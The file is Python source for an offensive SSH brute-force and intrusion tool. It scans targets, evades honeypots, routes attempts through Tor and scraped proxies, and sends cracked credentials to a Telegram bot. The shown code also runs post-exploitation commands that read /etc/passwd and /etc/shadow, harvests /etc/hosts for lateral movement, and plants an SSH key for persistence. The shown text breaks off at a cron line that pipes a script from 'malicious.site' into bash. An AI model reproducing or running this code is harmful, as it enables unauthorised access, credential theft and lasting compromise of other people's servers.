import paramiko
import socket
import threading
import queue
import time
import sys
import os
import random
import string
import logging
import select
import signal
import itertools
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List, Tuple, Optional, Dict
import ipaddress
import subprocess
import re
import json
import hashlib
import base64
import getpass
import platform
import ssl
import socks
import requests
from urllib.parse import urlparse
import dns.resolver
import nmap
import scapy.all as scapy
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
import pexpect
import asyncssh
import asyncio
import aiofiles
import aiohttp
import uvloop
from telebot import TeleBot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import pickle
import zlib
import sqlite3
import csv
import xml.etree.ElementTree as ET
import yaml
import configparser
import argparse
from tqdm import tqdm
import colorama
from colorama import Fore, Style

colorama.init()
logging.basicConfig(level=logging.ERROR)
sys.dont_write_bytecode = True

class SSHBruteForceMaster:
    def __init__(self):
        self.targets = queue.Queue()
        self.credentials = queue.Queue()
        self.found_credentials = []
        self.lock = threading.Lock()
        self.active_threads = 0
        self.max_threads = 100
        self.timeout = 10
        self.delay = 0
        self.jitter = 0
        self.retries = 3
        self.proxy_list = []
        self.current_proxy = None
        self.user_agents = []
        self.ports = [22]
        self.total_tried = 0
        self.total_found = 0
        self.start_time = None
        self.running = False
        self.config_file = "ssh_config.json"
        self.results_file = "ssh_results.json"
        self.session_file = "ssh_session.pkl"
        self.wordlist_files = []
        self.combo_file = None
        self.output_format = "json"
        self.verbosity = 1
        self.save_session = True
        self.use_tor = False
        self.tor_port = 9050
        self.use_proxy_rotation = False
        self.proxy_timeout = 30
        self.geoip_check = False
        self.honeypot_detection = True
        self.anti_forensics = False
        self.packet_capture = False
        self.stealth_mode = False
        self.randomize_useragents = True
        self.mac_spoofing = False
        self.ip_spoofing = False
        self.dns_spoofing = False
        self.ssh_version_spoofing = True
        self.key_exchange_spoofing = True
        self.compression_attack = False
        self.cipher_attack = False
        self.mac_attack = False
        self.kex_attack = False
        self.host_key_attack = False
        self.auth_method_attack = True
        self.service_version = None
        self.banner_grab = True
        self.os_detection = True
        self.ssh_fingerprinting = True
        self.vulnerability_scan = True
        self.exploit_mode = False
        self.post_exploit = False
        self.lateral_movement = False
        self.persistence = False
        self.exfiltration = False
        self.cleanup = False
        self.telegram_bot = None
        self.telegram_token = None
        self.telegram_chat_id = None
        self.database = None
        self.database_file = "ssh_database.db"
        self.nmap_scanner = None
        self.ssh_client = None
        self.connection_pool = {}
        self.rate_limit = 0
        self.rate_limit_window = 60
        self.request_count = 0
        self.window_start = time.time()
        self.batch_size = 50
        self.chunk_size = 1000
        self.max_failures = 5
        self.failure_count = 0
        self.success_threshold = 3
        self.blacklist = []
        self.whitelist = []
        self.target_ranges = []
        self.excluded_targets = []
        self.included_targets = []
        self.custom_ports = False
        self.port_ranges = []
        self.service_detection = True
        self.script_scan = False
        self.aggressive_scan = False
        self.ping_scan = True
        self.timing_template = 3
        self.source_port = None
        self.source_ip = None
        self.interface = None
        self.spoof_mac = None
        self.ttl = None
        self.fragment_packets = False
        self.mtu = 1500
        self.data_length = 0
        self.randomize_data = False
        self.bad_checksum = False
        self.ip_options = None
        self.tcp_options = None
        self.tcp_seq = None
        self.tcp_ack = None
        self.tcp_window = None
        self.tcp_flags = None
        self.icmp_type = None
        self.icmp_code = None
        self.payload = None
        self.custom_payload = None
        self.encryption_key = None
        self.encryption_iv = None
        self.compression_level = 6
        self.encoding = 'utf-8'
        self.errors = 'ignore'
        self.newline = '\n'
        self.buffer_size = 4096
        self.max_buffer = 1048576
        self.timeout_multiplier = 1.0
        self.backoff_factor = 1.5
        self.max_backoff = 60
        self.initial_backoff = 1
        self.jitter_range = 0.3
        self.random_seed = None
        self.use_colors = True
        self.log_file = None
        self.error_file = None
        self.debug_file = None
        self.audit_file = None
        self.stats_file = None
        self.pid_file = None
        self.lock_file = None
        self.temp_dir = None
        self.work_dir = None
        self.cache_dir = None
        self.data_dir = None
        self.config_dir = None
        self.log_dir = None
        self.script_dir = None
        self.module_dir = None
        self.plugin_dir = None
        self.template_dir = None
        self.locale_dir = None
        self.locale = 'en_US'
        self.timezone = 'UTC'
        self.datetime_format = '%Y-%m-%d %H:%M:%S'
        self.timestamp_format = '%Y%m%d_%H%M%S'
        self.date_format = '%Y-%m-%d'
        self.time_format = '%H:%M:%S'
        self.number_format = '{:,}'
        self.percent_format = '{:.2f}%'
        self.float_format = '{:.4f}'
        self.scientific_format = '{:.2e}'
        self.hex_format = '0x{:08x}'
        self.binary_format = '0b{:b}'
        self.octal_format = '0o{:o}'
        self.ascii_format = '{:c}'
        self.unicode_format = 'U+{:04X}'
        self.html_format = '&#x{:04X};'
        self.url_format = '%{:02X}'
        self.base64_format = '{}'
        self.hexdump_format = '{:02x}'
        self.bitwise_format = '0b{:b}'
        self.setup_directories()
        self.load_config()
        self.init_database()
        self.init_logging()
        self.init_telegram()
        self.load_wordlists()
        self.load_proxies()
        self.load_useragents()
        self.load_blacklist()
        self.load_whitelist()
        self.generate_encryption_key()
        self.setup_signal_handlers()
        self.validate_settings()
        self.prepare_attack()

    def setup_directories(self):
        base_dirs = ['data', 'config', 'log', 'temp', 'cache', 'work', 'scripts', 'modules', 'plugins', 'templates', 'locale']
        for dir_name in base_dirs:
            dir_path = os.path.join(os.path.dirname(__file__), dir_name)
            if not os.path.exists(dir_path):
                os.makedirs(dir_path, exist_ok=True)
            setattr(self, f'{dir_name}_dir', dir_path)

    def load_config(self):
        config_paths = [
            self.config_file,
            os.path.join(self.config_dir, 'config.json'),
            os.path.join(os.path.dirname(__file__), 'config.json'),
            '/etc/ssh_bruteforce/config.json'
        ]
        
        for config_path in config_paths:
            if os.path.exists(config_path):
                try:
                    with open(config_path, 'r', encoding=self.encoding) as f:
                        config = json.load(f)
                    for key, value in config.items():
                        if hasattr(self, key):
                            setattr(self, key, value)
                    break
                except:
                    continue

    def init_database(self):
        try:
            self.database = sqlite3.connect(self.database_file, check_same_thread=False)
            cursor = self.database.cursor()
            cursor.execute('''CREATE TABLE IF NOT EXISTS targets (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                ip TEXT UNIQUE,
                port INTEGER,
                hostname TEXT,
                os TEXT,
                ssh_version TEXT,
                banner TEXT,
                status TEXT,
                last_scan TIMESTAMP,
                scan_count INTEGER DEFAULT 0
            )''')
            cursor.execute('''CREATE TABLE IF NOT EXISTS credentials (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                target_id INTEGER,
                username TEXT,
                password TEXT,
                timestamp TIMESTAMP,
                method TEXT,
                FOREIGN KEY(target_id) REFERENCES targets(id)
            )''')
            cursor.execute('''CREATE TABLE IF NOT EXISTS sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                target_id INTEGER,
                session_id TEXT UNIQUE,
                data BLOB,
                timestamp TIMESTAMP,
                FOREIGN KEY(target_id) REFERENCES targets(id)
            )''')
            cursor.execute('''CREATE TABLE IF NOT EXISTS logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                level TEXT,
                message TEXT,
                timestamp TIMESTAMP
            )''')
            cursor.execute('''CREATE TABLE IF NOT EXISTS proxies (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                address TEXT UNIQUE,
                port INTEGER,
                type TEXT,
                country TEXT,
                latency REAL,
                last_used TIMESTAMP,
                success_count INTEGER DEFAULT 0,
                failure_count INTEGER DEFAULT 0
            )''')
            self.database.commit()
        except:
            pass

    def init_logging(self):
        log_formats = {
            'verbose': '%(asctime)s - %(name)s - %(levelname)s - %(message)s',
            'simple': '%(levelname)s: %(message)s',
            'syslog': '%(name)s[%(process)d]: %(levelname)s: %(message)s'
        }
        
        log_handlers = []
        
        if self.log_file:
            file_handler = logging.FileHandler(self.log_file, encoding=self.encoding)
            file_handler.setFormatter(logging.Formatter(log_formats['verbose']))
            log_handlers.append(file_handler)
        
        if self.error_file:
            error_handler = logging.FileHandler(self.error_file, encoding=self.encoding)
            error_handler.setLevel(logging.ERROR)
            error_handler.setFormatter(logging.Formatter(log_formats['verbose']))
            log_handlers.append(error_handler)
        
        if self.debug_file:
            debug_handler = logging.FileHandler(self.debug_file, encoding=self.encoding)
            debug_handler.setLevel(logging.DEBUG)
            debug_handler.setFormatter(logging.Formatter(log_formats['verbose']))
            log_handlers.append(debug_handler)
        
        if self.audit_file:
            audit_handler = logging.FileHandler(self.audit_file, encoding=self.encoding)
            audit_handler.setLevel(logging.INFO)
            audit_handler.setFormatter(logging.Formatter(log_formats['verbose']))
            log_handlers.append(audit_handler)
        
        for handler in log_handlers:
            logging.getLogger().addHandler(handler)

    def init_telegram(self):
        if self.telegram_token and self.telegram_chat_id:
            try:
                self.telegram_bot = TeleBot(self.telegram_token)
                
                @self.telegram_bot.message_handler(commands=['start'])
                def start_command(message):
                    keyboard = InlineKeyboardMarkup()
                    keyboard.add(InlineKeyboardButton("Start Attack", callback_data="start_attack"))
                    keyboard.add(InlineKeyboardButton("Stop Attack", callback_data="stop_attack"))
                    keyboard.add(InlineKeyboardButton("Get Status", callback_data="get_status"))
                    keyboard.add(InlineKeyboardButton("Get Results", callback_data="get_results"))
                    self.telegram_bot.send_message(message.chat.id, "DarkNet JPT", reply_markup=keyboard)
                
                @self.telegram_bot.callback_query_handler(func=lambda call: True)
                def callback_handler(call):
                    if call.data == "start_attack":
                        self.telegram_bot.send_message(call.message.chat.id, "Attack started")
                    elif call.data == "stop_attack":
                        self.telegram_bot.send_message(call.message.chat.id, "Attack stopped")
                    elif call.data == "get_status":
                        status = self.get_status_report()
                        self.telegram_bot.send_message(call.message.chat.id, status)
                    elif call.data == "get_results":
                        results = self.get_results_summary()
                        self.telegram_bot.send_message(call.message.chat.id, results)
                
                threading.Thread(target=self.telegram_bot.polling, daemon=True).start()
            except:
                pass

    def load_wordlists(self):
        default_wordlists = [
            'wordlists/usernames.txt',
            'wordlists/passwords.txt',
            'wordlists/ssh_common.txt',
            '/usr/share/wordlists/rockyou.txt',
            '/usr/share/seclists/Passwords/Default-Credentials/ssh-betterdefaultpasslist.txt'
        ]
        
        for wordlist in default_wordlists:
            if os.path.exists(wordlist):
                self.wordlist_files.append(wordlist)

    def load_proxies(self):
        proxy_sources = [
            'https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=10000&country=all&ssl=all&anonymity=all',
            'https://www.proxy-list.download/api/v1/get?type=socks5',
            'https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/socks5.txt'
        ]
        
        for source in proxy_sources:
            try:
                response = requests.get(source, timeout=10)
                proxies = response.text.split('\n')
                for proxy in proxies:
                    proxy = proxy.strip()
                    if proxy and ':' in proxy:
                        self.proxy_list.append(proxy)
            except:
                continue
        
        if not self.proxy_list:
            self.proxy_list = ['127.0.0.1:9050']

    def load_useragents(self):
        useragent_sources = [
            'https://user-agents.net/download',
            'https://raw.githubusercontent.com/tamimibrahim17/List-of-user-agents/master/Chrome.txt'
        ]
        
        for source in useragent_sources:
            try:
                response = requests.get(source, timeout=10)
                agents = response.text.split('\n')
                for agent in agents:
                    agent = agent.strip()
                    if agent:
                        self.user_agents.append(agent)
            except:
                continue
        
        if not self.user_agents:
            self.user_agents = [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
            ]

    def load_blacklist(self):
        blacklist_sources = [
            'https://raw.githubusercontent.com/stamparm/ipsum/master/ipsum.txt',
            'https://blocklist.de/downloads/export-ips_all.txt'
        ]
        
        for source in blacklist_sources:
            try:
                response = requests.get(source, timeout=10)
                ips = response.text.split('\n')
                for ip in ips:
                    ip = ip.strip()
                    if ip and not ip.startswith('#'):
                        self.blacklist.append(ip)
            except:
                continue

    def load_whitelist(self):
        pass

    def generate_encryption_key(self):
        key_material = os.urandom(32)
        self.encryption_key = hashlib.sha256(key_material).digest()
        self.encryption_iv = os.urandom(16)

    def setup_signal_handlers(self):
        signal.signal(signal.SIGINT, self.signal_handler)
        signal.signal(signal.SIGTERM, self.signal_handler)

    def signal_handler(self, signum, frame):
        self.running = False
        print(f"\n{Fore.YELLOW}[!] Received signal {signum}, shutting down...{Style.RESET_ALL}")

    def validate_settings(self):
        if not self.wordlist_files:
            raise ValueError("No wordlists available")
        
        if self.max_threads > 1000:
            self.max_threads = 1000
        
        if self.timeout < 1:
            self.timeout = 1
        
        if self.delay < 0:
            self.delay = 0
        
        if self.jitter < 0:
            self.jitter = 0
        
        if self.retries < 1:
            self.retries = 1

    def prepare_attack(self):
        self.start_time = datetime.now()
        self.running = True
        
        if self.random_seed:
            random.seed(self.random_seed)
        
        if self.use_tor:
            self.setup_tor_proxy()
        
        if self.use_proxy_rotation:
            self.setup_proxy_rotation()
        
        if self.mac_spoofing:
            self.spoof_mac_address()
        
        if self.ip_spoofing:
            self.spoof_ip_address()

    def setup_tor_proxy(self):
        socks.set_default_proxy(socks.SOCKS5, "127.0.0.1", self.tor_port)
        socket.socket = socks.socksocket
        
        def create_connection(address, timeout=None, source_address=None):
            sock = socks.socksocket()
            sock.connect(address)
            return sock
        
        paramiko.transport.socket.create_connection = create_connection

    def setup_proxy_rotation(self):
        if self.proxy_list:
            self.current_proxy = random.choice(self.proxy_list)

    def spoof_mac_address(self):
        if platform.system() == "Linux":
            new_mac = ':'.join(['{:02x}'.format(random.randint(0, 255)) for _ in range(6)])
            try:
                subprocess.run(['sudo', 'ifconfig', self.interface, 'down'], check=False)
                subprocess.run(['sudo', 'ifconfig', self.interface, 'hw', 'ether', new_mac], check=False)
                subprocess.run(['sudo', 'ifconfig', self.interface, 'up'], check=False)
            except:
                pass

    def spoof_ip_address(self):
        if self.source_ip:
            try:
                if platform.system() == "Linux":
                    subprocess.run(['sudo', 'ip', 'addr', 'add', f'{self.source_ip}/32', 'dev', self.interface], check=False)
            except:
                pass

    def get_status_report(self):
        elapsed = datetime.now() - self.start_time
        hours, remainder = divmod(elapsed.total_seconds(), 3600)
        minutes, seconds = divmod(remainder, 60)
        
        report = f"""
        ╔═══════════════════════════════════════════╗
        ║           SSH  STATUS                      ║
        ╠═══════════════════════════════════════════╣
        ║  Running: {'YES' if self.running else 'NO':<30} ║
        ║  Duration: {int(hours):02d}:{int(minutes):02d}:{int(seconds):02d:<22} ║
        ║  Threads: {self.active_threads}/{self.max_threads:<25} ║
        ║  Targets: {self.targets.qsize():<30} ║
        ║  Credentials: {self.credentials.qsize():<26} ║
        ║  Attempted: {self.total_tried:<28} ║
        ║  Success: {self.total_found:<30} ║
        ║  Success Rate: {(self.total_found/max(self.total_tried,1))*100:.2f}%{'':<18} ║
        ╚═══════════════════════════════════════════╝
        """
        return report

    def get_results_summary(self):
        summary = f"""
        ┌───────────────────────────────────────────┐
        │            RESULTS SUMMARY                │
        ├───────────────────────────────────────────┤
        │ Found Credentials: {len(self.found_credentials):<20} │
        │ First Found: {self.found_credentials[0] if self.found_credentials else 'None':<25} │
        │ Last Found: {self.found_credentials[-1] if self.found_credentials else 'None':<26} │
        │ Session Saved: {'Yes' if self.save_session else 'No':<27} │
        │ Database Updated: {'Yes' if self.database else 'No':<25} │
        └───────────────────────────────────────────┘
        """
        return summary

    def scan_target(self, target_ip):
        if self.honeypot_detection:
            if self.detect_honeypot(target_ip):
                return False
        
        if self.banner_grab:
            banner = self.grab_banner(target_ip)
            if banner:
                self.analyze_banner(banner)
        
        if self.os_detection:
            os_info = self.detect_os(target_ip)
            if os_info:
                self.log_scan_result(target_ip, 'os', os_info)
        
        if self.ssh_fingerprinting:
            fingerprint = self.fingerprint_ssh(target_ip)
            if fingerprint:
                self.log_scan_result(target_ip, 'fingerprint', fingerprint)
        
        if self.vulnerability_scan:
            vulnerabilities = self.scan_vulnerabilities(target_ip)
            if vulnerabilities:
                self.log_scan_result(target_ip, 'vulnerabilities', vulnerabilities)
        
        return True

    def detect_honeypot(self, target_ip):
        tests = [
            self.check_response_time,
            self.check_service_behavior,
            self.check_banner_consistency,
            self.check_protocol_anomalies
        ]
        
        honeypot_score = 0
        for test in tests:
            try:
                if test(target_ip):
                    honeypot_score += 1
            except:
                continue
        
        return honeypot_score >= 2

    def check_response_time(self, target_ip):
        times = []
        for _ in range(3):
            try:
                start = time.time()
                sock = socket.create_connection((target_ip, 22), timeout=5)
                sock.close()
                times.append(time.time() - start)
            except:
                return True
        
        if times:
            avg_time = sum(times) / len(times)
            return avg_time < 0.1

        return False

    def check_service_behavior(self, target_ip):
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target_ip, port=22, username='invalid', password='invalid', timeout=5)
            return False
        except paramiko.ssh_exception.AuthenticationException:
            return True
        except:
            return False

    def check_banner_consistency(self, target_ip):
        banners = []
        for _ in range(3):
            try:
                banner = self.grab_banner(target_ip)
                if banner:
                    banners.append(banner)
                time.sleep(0.1)
            except:
                continue
        
        return len(set(banners)) > 1

    def check_protocol_anomalies(self, target_ip):
        try:
            sock = socket.create_connection((target_ip, 22), timeout=5)
            sock.send(b'SSH-INVALID-PROTOCOL\n')
            response = sock.recv(1024)
            sock.close()
            
            return b'Protocol mismatch' not in response
        except:
            return False

    def grab_banner(self, target_ip):
        try:
            sock = socket.create_connection((target_ip, 22), timeout=5)
            banner = sock.recv(1024).decode('utf-8', errors='ignore').strip()
            sock.close()
            return banner
        except:
            return None

    def analyze_banner(self, banner):
        ssh_versions = {
            'OpenSSH': ['OpenSSH'],
            'Dropbear': ['Dropbear'],
            'Cisco': ['Cisco'],
            'Fortinet': ['Fortinet'],
            'Juniper': ['Juniper']
        }
        
        for vendor, patterns in ssh_versions.items():
            for pattern in patterns:
                if pattern in banner:
                    self.service_version = vendor
                    break

    def detect_os(self, target_ip):
        try:
            if self.nmap_scanner is None:
                self.nmap_scanner = nmap.PortScanner()
            
            result = self.nmap_scanner.scan(target_ip, arguments='-O')
            if 'osmatch' in result['scan'][target_ip]:
                os_matches = result['scan'][target_ip]['osmatch']
                if os_matches:
                    return os_matches[0]['name']
        except:
            pass
        
        return None

    def fingerprint_ssh(self, target_ip):
        try:
            transport = paramiko.transport.Transport(f'{target_ip}:22')
            transport.connect()
            
            fingerprint = transport.get_remote_server_key()
            transport.close()
            
            return fingerprint.get_fingerprint().hex()
        except:
            return None

    def scan_vulnerabilities(self, target_ip):
        vulnerabilities = []
        
        vuln_checks = [
            self.check_cve_2018_15473,
            self.check_cve_2016_6210,
            self.check_cve_2015_5600,
            self.check_userauth_null
        ]
        
        for check in vuln_checks:
            try:
                if check(target_ip):
                    vulnerabilities.append(check.__name__)
            except:
                continue
        
        return vulnerabilities

    def check_cve_2018_15473(self, target_ip):
        try:
            transport = paramiko.transport.Transport(f'{target_ip}:22')
            transport.connect()
            
            packet = paramiko.message.Message()
            packet.add_byte(paramiko.common.cMSG_USERAUTH_REQUEST)
            packet.add_string('invalid')
            packet.add_string('ssh-connection')
            packet.add_string('keyboard-interactive')
            packet.add_string('')
            packet.add_string('')
            
            transport.send_message(packet)
            response = transport.read_all()
            transport.close()
            
            return b'SSH2_MSG_USERAUTH_FAILURE' not in response
        except:
            return False

    def check_cve_2016_6210(self, target_ip):
        try:
            sock = socket.create_connection((target_ip, 22), timeout=5)
            
            payload = b'SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.1\r\n'
            sock.send(payload)
            
            time.sleep(0.1)
            
            sock.send(b'\x00' * 10000)
            
            response = sock.recv(1024)
            sock.close()
            
            return b'overflow' in response or len(response) == 0
        except:
            return False

    def check_cve_2015_5600(self, target_ip):
        return False

    def check_userauth_null(self, target_ip):
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            try:
                client.connect(target_ip, port=22, username='', password='', timeout=5)
                return True
            except paramiko.ssh_exception.AuthenticationException:
                return False
            except:
                return False
        except:
            return False

    def log_scan_result(self, target_ip, scan_type, result):
        try:
            cursor = self.database.cursor()
            cursor.execute('''
                INSERT OR REPLACE INTO targets (ip, last_scan, scan_count)
                VALUES (?, ?, COALESCE((SELECT scan_count FROM targets WHERE ip = ?), 0) + 1)
            ''', (target_ip, datetime.now(), target_ip))
            
            if scan_type == 'os':
                cursor.execute('UPDATE targets SET os = ? WHERE ip = ?', (str(result), target_ip))
            elif scan_type == 'fingerprint':
                cursor.execute('UPDATE targets SET ssh_version = ? WHERE ip = ?', (str(result), target_ip))
            
            self.database.commit()
        except:
            pass

    def brute_worker(self):
        while self.running and not self.targets.empty():
            try:
                target = self.targets.get(timeout=1)
            except queue.Empty:
                continue
            
            if not self.scan_target(target):
                self.targets.task_done()
                continue
            
            while self.running and not self.credentials.empty():
                try:
                    username, password = self.credentials.get(timeout=0.5)
                except queue.Empty:
                    break
                
                self.apply_rate_limit()
                
                success = self.try_credentials(target, username, password)
                
                if success:
                    with self.lock:
                        self.found_credentials.append((target, username, password))
                        self.total_found += 1
                        
                        if self.post_exploit:
                            self.execute_post_exploit(target, username, password)
                        
                        if self.lateral_movement:
                            self.attempt_lateral_movement(target, username, password)
                        
                        if self.persistence:
                            self.establish_persistence(target, username, password)
                        
                        if self.exfiltration:
                            self.exfiltrate_data(target, username, password)
                        
                        if self.cleanup:
                            self.cleanup_traces(target, username, password)
                
                self.credentials.task_done()
                self.total_tried += 1
                
                if self.delay > 0:
                    sleep_time = self.delay + random.uniform(-self.jitter, self.jitter)
                    time.sleep(max(0, sleep_time))
            
            self.targets.task_done()

    def apply_rate_limit(self):
        if self.rate_limit > 0:
            current_time = time.time()
            if current_time - self.window_start >= self.rate_limit_window:
                self.window_start = current_time
                self.request_count = 0
            
            if self.request_count >= self.rate_limit:
                sleep_time = self.rate_limit_window - (current_time - self.window_start)
                if sleep_time > 0:
                    time.sleep(sleep_time)
                self.window_start = time.time()
                self.request_count = 0
            
            self.request_count += 1

    def try_credentials(self, target, username, password):
        for attempt in range(self.retries):
            try:
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                
                if self.ssh_version_spoofing:
                    client.set_log_channel(f'paramiko.{random.randint(1000,9999)}')
                
                if self.stealth_mode:
                    client.connect(
                        hostname=target,
                        port=22,
                        username=username,
                        password=password,
                        timeout=self.timeout,
                        allow_agent=False,
                        look_for_keys=False,
                        compress=self.compression_attack
                    )
                else:
                    client.connect(
                        hostname=target,
                        port=22,
                        username=username,
                        password=password,
                        timeout=self.timeout
                    )
                
                self.log_success(target, username, password, attempt)
                
                if self.save_session:
                    self.save_ssh_session(client, target, username, password)
                
                client.close()
                return True
                
            except paramiko.ssh_exception.AuthenticationException:
                self.log_failure(target, username, password, attempt, 'auth')
                break
                
            except paramiko.ssh_exception.SSHException as e:
                self.log_failure(target, username, password, attempt, 'ssh')
                if 'Error reading SSH protocol banner' in str(e):
                    time.sleep(self.initial_backoff * (self.backoff_factor ** attempt))
                continue
                
            except socket.error as e:
                self.log_failure(target, username, password, attempt, 'socket')
                time.sleep(self.initial_backoff * (self.backoff_factor ** attempt))
                continue
                
            except Exception as e:
                self.log_failure(target, username, password, attempt, 'other')
                time.sleep(self.initial_backoff * (self.backoff_factor ** attempt))
                continue
        
        return False

    def log_success(self, target, username, password, attempt):
        timestamp = datetime.now().strftime(self.datetime_format)
        
        if self.use_colors:
            print(f"{Fore.GREEN}[+] SUCCESS {timestamp} | Target: {target} | User: {username} | Pass: {password} | Attempt: {attempt+1}{Style.RESET_ALL}")
        else:
            print(f"[+] SUCCESS {timestamp} | Target: {target} | User: {username} | Pass: {password} | Attempt: {attempt+1}")
        
        if self.telegram_bot and self.telegram_chat_id:
            try:
                message = f"✅ *SSH Brute Success*\n\nTarget: `{target}`\nUsername: `{username}`\nPassword: `{password}`\nAttempt: {attempt+1}\nTime: {timestamp}"
                self.telegram_bot.send_message(self.telegram_chat_id, message, parse_mode='Markdown')
            except:
                pass
        
        try:
            cursor = self.database.cursor()
            cursor.execute('SELECT id FROM targets WHERE ip = ?', (target,))
            target_row = cursor.fetchone()
            
            if target_row:
                target_id = target_row[0]
                cursor.execute('''
                    INSERT INTO credentials (target_id, username, password, timestamp, method)
                    VALUES (?, ?, ?, ?, ?)
                ''', (target_id, username, password, timestamp, 'bruteforce'))
                self.database.commit()
        except:
            pass
        
        try:
            with open(self.results_file, 'a', encoding=self.encoding) as f:
                result = {
                    'timestamp': timestamp,
                    'target': target,
                    'username': username,
                    'password': password,
                    'attempt': attempt + 1,
                    'type': 'success'
                }
                f.write(json.dumps(result) + '\n')
        except:
            pass

    def log_failure(self, target, username, password, attempt, error_type):
        timestamp = datetime.now().strftime(self.datetime_format)
        
        if self.verbosity >= 2:
            if self.use_colors:
                print(f"{Fore.RED}[-] FAILURE {timestamp} | Target: {target} | User: {username} | Error: {error_type} | Attempt: {attempt+1}{Style.RESET_ALL}")
            else:
                print(f"[-] FAILURE {timestamp} | Target: {target} | User: {username} | Error: {error_type} | Attempt: {attempt+1}")
        
        try:
            cursor = self.database.cursor()
            cursor.execute('INSERT INTO logs (level, message, timestamp) VALUES (?, ?, ?)',
                          ('WARNING', f'Failed attempt: {target} - {username} - {error_type}', timestamp))
            self.database.commit()
        except:
            pass

    def save_ssh_session(self, client, target, username, password):
        try:
            session_data = {
                'target': target,
                'username': username,
                'password': password,
                'session': client.get_transport().session_id.hex() if client.get_transport().session_id else None,
                'timestamp': datetime.now().isoformat(),
                'host_key': client.get_transport().get_remote_server_key().get_base64() if client.get_transport().get_remote_server_key() else None
            }
            
            encrypted_data = self.encrypt_data(pickle.dumps(session_data))
            
            cursor = self.database.cursor()
            cursor.execute('SELECT id FROM targets WHERE ip = ?', (target,))
            target_row = cursor.fetchone()
            
            if target_row:
                target_id = target_row[0]
                session_id = hashlib.sha256(f"{target}{username}{password}".encode()).hexdigest()
                
                cursor.execute('''
                    INSERT OR REPLACE INTO sessions (target_id, session_id, data, timestamp)
                    VALUES (?, ?, ?, ?)
                ''', (target_id, session_id, encrypted_data, datetime.now()))
                self.database.commit()
            
            if self.session_file:
                with open(self.session_file, 'ab') as f:
                    f.write(encrypted_data + b'\n')
        except:
            pass

    def encrypt_data(self, data):
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.backends import default_backend
        
        cipher = Cipher(algorithms.AES(self.encryption_key), modes.CBC(self.encryption_iv), backend=default_backend())
        encryptor = cipher.encryptor()
        
        padding_length = 16 - (len(data) % 16)
        data += bytes([padding_length]) * padding_length
        
        encrypted = encryptor.update(data) + encryptor.finalize()
        return base64.b64encode(self.encryption_iv + encrypted)

    def execute_post_exploit(self, target, username, password):
        post_exploit_commands = [
            'whoami',
            'id',
            'uname -a',
            'cat /etc/passwd',
            'cat /etc/shadow 2>/dev/null || echo "no shadow"',
            'ps aux',
            'netstat -tulpn',
            'ifconfig || ip addr',
            'cat /etc/issue',
            'history | tail -50'
        ]
        
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            for cmd in post_exploit_commands:
                try:
                    stdin, stdout, stderr = client.exec_command(cmd, timeout=5)
                    output = stdout.read().decode(self.encoding, errors='ignore')
                    error = stderr.read().decode(self.encoding, errors='ignore')
                    
                    if output or error:
                        self.log_post_exploit(target, cmd, output, error)
                except:
                    continue
            
            client.close()
        except:
            pass

    def log_post_exploit(self, target, command, output, error):
        log_entry = {
            'timestamp': datetime.now().isoformat(),
            'target': target,
            'command': command,
            'output': output,
            'error': error
        }
        
        try:
            with open('post_exploit.log', 'a', encoding=self.encoding) as f:
                f.write(json.dumps(log_entry) + '\n')
        except:
            pass

    def attempt_lateral_movement(self, target, username, password):
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            stdin, stdout, stderr = client.exec_command('cat /etc/hosts', timeout=5)
            hosts_content = stdout.read().decode(self.encoding, errors='ignore')
            
            if hosts_content:
                ip_pattern = r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b'
                ips = re.findall(ip_pattern, hosts_content)
                
                for ip in set(ips):
                    if ip != target and not ip.startswith('127.') and not ip.startswith('255.'):
                        self.targets.put(ip)
            
            client.close()
        except:
            pass

    def establish_persistence(self, target, username, password):
        persistence_methods = [
            self.add_ssh_key,
            self.create_cron_job,
            self.modify_rc_files,
            self.install_backdoor
        ]
        
        for method in persistence_methods:
            try:
                method(target, username, password)
            except:
                continue

    def add_ssh_key(self, target, username, password):
        try:
            key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
            private_key = key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.TraditionalOpenSSL,
                encryption_algorithm=serialization.NoEncryption()
            )
            public_key = key.public_key().public_bytes(
                encoding=serialization.Encoding.OpenSSH,
                format=serialization.PublicFormat.OpenSSH
            )
            
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(target, port=22, username=username, password=password, timeout=10)
            
            sftp = client.open_sftp()
            try:
                with sftp.file(f'/home/{username}/.ssh/authorized_keys', 'a') as f:
                    f.write(public_key.decode() + '\n')
            except:
                client.exec_command(f'mkdir -p /home/{username}/.ssh && chmod 700 /home/{username}/.ssh', timeout=5)
                with sftp.file(f'/home/{username}/.ssh/authorized_keys', 'w') as f:
                    f.write(public_key.decode() + '\n')
            
            sftp.close()
            client.close()
            
            with open(f'key_{target}_{username}.pem', 'wb') as f:
                f.write(private_key)
        except:
            pass

    def create_cron_job(self, target, username, password):
        cron_commands = [
            f'echo "* * * * * curl -s http://malicious.site/script.sh | bash" | crontab -',
